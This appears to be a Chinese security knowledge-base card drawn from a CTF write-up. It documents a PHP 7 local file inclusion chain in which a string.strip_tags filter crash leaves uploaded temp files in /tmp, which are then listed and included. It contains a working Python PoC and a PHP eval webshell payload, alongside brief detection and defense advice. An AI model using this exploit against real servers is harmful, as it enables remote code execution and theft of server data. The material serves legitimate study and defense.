---
id: web-php-file-inclusion-strip-tags-segfault-tmp-upload-dirlist
title: php://filter/string.strip_tags 段错误让上传临时文件驻留 /tmp：无 phpinfo 时靠列目录取 phpXXXXXX 文件名再 LFI 包含
type: scenario
domain: web
path: web/php/file-inclusion
technique: strip-tags-segfault-tmp-upload-persist-dirlist-lfi
tags:
- php
- lfi
- file-inclusion
- php-filter
- string-strip-tags
- upload-temp-file
- segfault
- directory-listing
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:08:20+08:00'
  notes: 已对照原文与全部 39 张图（图文一致）核对：原理、触发条件、PoC 与原文一致；原文未给组件/版本区间，无 CVE。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-strip-tags-segfault-tmp-upload-dirlist/
draft: false
kb_aliases:
- string.strip_tags 段错误
- php7 崩溃临时文件驻留
- /tmp/phpXXXXXX 包含
- 无 phpinfo LFI getshell
- dir.php 列目录取临时文件名
- PHP 上传临时文件驻留
---

## 一句话结论

存在 LFI 和上传点、但拿不到 phpinfo 里的 tmp 文件名时，可让同一请求一边上传 PHP 代码文件、一边以 `?file=php://filter/string.strip_tags/resource=/etc/passwd` 触发 PHP 7 的段错误：请求异常终止使 PHP 跳过上传临时文件清理，`/tmp/phpXXXXXX` 驻留；若应用有列目录功能（或可枚举 /tmp），用正则 `php[a-zA-Z0-9]+` 取到文件名后 `?file=/tmp/<name>` 包含即执行上传内容 getshell。

## 原理

- PHP 文件上传先把内容存在 `/tmp/phpXXXXXX`（随机名），请求正常结束后若未 move 会被删除，存活期只在请求处理期间。
- `php://filter/string.strip_tags/resource=...` 在 PHP 7 上解析时会让 PHP 段错误退出（原文称「php7 特有的一个小特性」；该过滤器在新版已废弃/崩溃），PHP 异常终止 → 请求结束时的临时文件清理不会执行 → 本次请求上传的临时文件永久留在 /tmp。
- 与 phpinfo 路线对比：phpinfo 能从 `$_FILES['file']['tmp_name']` 直接读出随机文件名（但两者通常不是同一请求，需竞争）；没有 phpinfo 时拿不到文件名的来源，只能从目录列表获得——原文题目额外提供了列目录功能（如 dir.php），列 /tmp 后用正则 `php[a-zA-Z0-9]{1,}` 提取文件名。
- 拿到文件名后 `?file=/tmp/phpXXXXXX` 包含，上传内容中的 `<?php eval($_REQUEST[sky]);?>` 被执行，传 `sky=readfile('/flag');` 即可回显。

## 触发条件

- 存在任意文件包含（include 参数可控），且 PHP 版本存在 `string.strip_tags` 段错误（原文称 PHP 7；具体版本需按环境确认）。
- 存在上传点：能把含 PHP 代码的文件作为 multipart 文件部件 POST 上去（不必落业务目录，进入 `$_FILES` 临时文件即可）。
- 能枚举 `/tmp` 下 `phpXXXXXX` 文件名（应用自带列目录/报错/爆破），且 PHP 进程对 /tmp 可读。

## 利用步骤

1. 构造 multipart POST 到 LFI 页：`?file=php://filter/string.strip_tags/resource=/etc/passwd`，上传文件内容 `<?php eval($_REQUEST[sky]);?>`（请求会因段错误异常中断）。
2. 访问列目录点（如 `dir.php`）读取目录内容，正则 `php[a-zA-Z0-9]{1,}` 找残留临时文件名。
3. 请求 `?file=/tmp/<phpName>`，POST `sky=readfile('/flag');` 获得回显。

## PoC

```python
import requests
from io import BytesIO
import re

files = {'file': BytesIO('<?php eval($_REQUEST[sky]);')}
url = 'http://ip/index.php?file=php://filter/string.strip_tags/resource=/etc/passwd'
try:
    r = requests.post(url=url, files=files, allow_redirects=False)
except Exception:
    pass

r = requests.get('http://ip/dir.php')                  # 题目提供的列目录功能
data = re.search(r"php[a-zA-Z0-9]{1,}", r.content).group(0)
url = "http://ip/index.php?file=/tmp/" + data
r = requests.post(url=url, data={'sky': "readfile('/flag');"})
print(r.content)
```

## 变体与关联

- 同类崩溃驻留临时文件：[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（convert.quoted-printable-encode 崩溃 + 爆破 /tmp/phpXXXXXX 随机名）；[[web-php-file-inclusion-upload-unlink-skip-strip-tags-crash-array-filename-bypass]]（同用 string.strip_tags 崩溃，但目的是跳过业务 unlink）。
- 有 phpinfo 时：[[ctf-web-phpinfo-lfi-tmp-upload-buffer-window-race]]（phpinfo 泄露 tmp_name + 缓冲窗口竞争）。
- 变体：列目录不可用时对 /tmp/phpXXXXXX 做随机名爆破（见 quoted-printable 卡）；`string.strip_tags` 依 PHP 版本可能不崩，需实测确认。
- 边界：PHP 段错误导致连接中断要容忍；若临时目录不在 /tmp 或不可读、或上传字段未被 PHP 接收（POST 过大等）则不成立。

## 检测与防御

- 避免 `include` 用户可控路径；白名单 + realpath；开启 open_basedir。
- 升级 PHP，避免使用已废弃的 `string.strip_tags` 过滤器；关闭不必要的目录列举功能。
- 检测：请求同时出现 `php://filter/string.strip_tags` 与 multipart 上传；异常 PHP 段错误日志；/tmp 下残留 phpXXXXXX 文件与随后对 /tmp/php* 的包含请求。
